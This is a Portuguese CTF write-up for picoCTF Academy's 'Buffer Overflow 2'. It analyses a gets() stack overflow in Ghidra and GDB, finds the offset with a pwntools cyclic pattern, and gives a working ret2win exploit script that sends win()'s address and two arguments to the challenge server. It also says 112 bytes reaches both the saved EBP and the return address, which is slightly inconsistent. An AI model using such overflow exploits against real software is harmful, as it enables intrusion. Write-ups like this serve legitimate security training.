# Write-up — picoCTF Academy: Buffer Overflow 2

*Binary exploitation (pwn) — ret2win com argumentos*

## O desafio

Buffer Overflow 2 é o terceiro da série clássica de pwn do picoCTF (depois do 0 e do 1), resolvido aqui numa instância do picoCTF Academy hospedada em `xebec.cylabacademy.net`. A diferença para o Buffer Overflow 1 é que a função `win()` não basta ser chamada: ela também confere dois argumentos inteiros específicos antes de liberar a flag.

## TL;DR

A função `vuln()` lê a entrada com `gets()` num buffer sem checagem de tamanho. Isso permite sobrescrever o endereço de retorno na pilha, redirecionando a execução para `win()` — e, como `win()` espera dois argumentos, é preciso empilhar também esses valores logo depois do endereço de retorno falso.

## Análise do binário

Abrindo o `vuln` no Ghidra, a função chamada por `main()` para ler os dados é:

```c
void vuln(void)
{
  char local_70 [104];
  
  gets(local_70);
  puts(local_70);
  return;
}
```

Dois pontos chamam atenção:

* `gets()` não recebe limite de tamanho — qualquer entrada maior que 104 bytes estoura o buffer e começa a sobrescrever o resto do quadro de pilha (EBP salvo, endereço de retorno, e daí em diante).
* O nome `local_70` não é arbitrário: no Ghidra, `local_XX` indica o deslocamento em hexadecimal da variável em relação ao EBP. `0x70` em decimal é 112 — ou seja, a distância real entre o início do buffer e o EBP salvo é 112 bytes, não necessariamente "tamanho do array + 4" que normalmente se assume.

## Localizando os endereços

Com o binário aberto no GDB:

```
info address win
info address main
```

Isso deu os dois endereços usados no payload: `0x080491e6` para `win` e `0x080492f5` para `main` (usado como "endereço de retorno" depois de `win()` terminar, só para o programa não travar de forma feia).

## Descobrindo o offset com padrão cíclico

Em vez de ficar testando tamanhos de payload na tentativa e erro, rodei o binário localmente com um padrão cíclico do pwntools, deixei ele estourar e usei `cyclic_find` pra achar o offset exato até o endereço de retorno:

```python
from pwn import *

p = process("./vuln")

payload = cyclic(200)  # bem maior que o buffer, só pra garantir o crash
p.sendline(payload)
p.wait()

core = p.corefile
offset = cyclic_find(core.eip)
log.info(f"Offset até o endereço de retorno: {offset}")
```

O resultado foi offset = 112 — batendo exatamente com o que a análise do Ghidra já indicava: `local_70` está a `0x70` (112 em decimal) bytes do EBP salvo, então é justamente aí que o endereço de retorno começa a ser sobrescrito. As duas abordagens convergindo pro mesmo número é uma boa confirmação de que o offset está certo, sem depender de chute.

## Exploit final

Com o offset confirmado em 112, montei o payload completo: lixo até o endereço de retorno, o endereço de `win()`, um endereço de retorno "de mentira" (`main`) para o programa não travar feio depois, e os dois argumentos que `win()` espera.

```python
from pwn import *

p = remote("xebec.cylabacademy.net", 21744)
payload = b'A' * 112
payload += p32(0x080491e6)  # endereço de win (via "info address win" no GDB)
payload += p32(0x80492f5)   # endereço de retorno (endereço de main, via "info address main")
payload += p32(-0x35010ff3, sign='signed')  # argumento 1
payload += p32(-0xff20ff3, sign='signed')   # argumento 2
p.sendline(payload)
print(p.recvall().decode('utf-8', errors='replace'))
```

## Resultado

Com o offset de 112 bytes, o payload sobrescreve exatamente o endereço de retorno de `vuln()` com o endereço de `win()`, empilha um endereço de retorno "de mentira" (`main`) e, logo em seguida, os dois argumentos esperados. `win()` então abre o `flag.txt` do servidor remoto e imprime seu conteúdo — que veio no formato `academy{...}`, como nos outros desafios dessa série no picoCTF Academy.
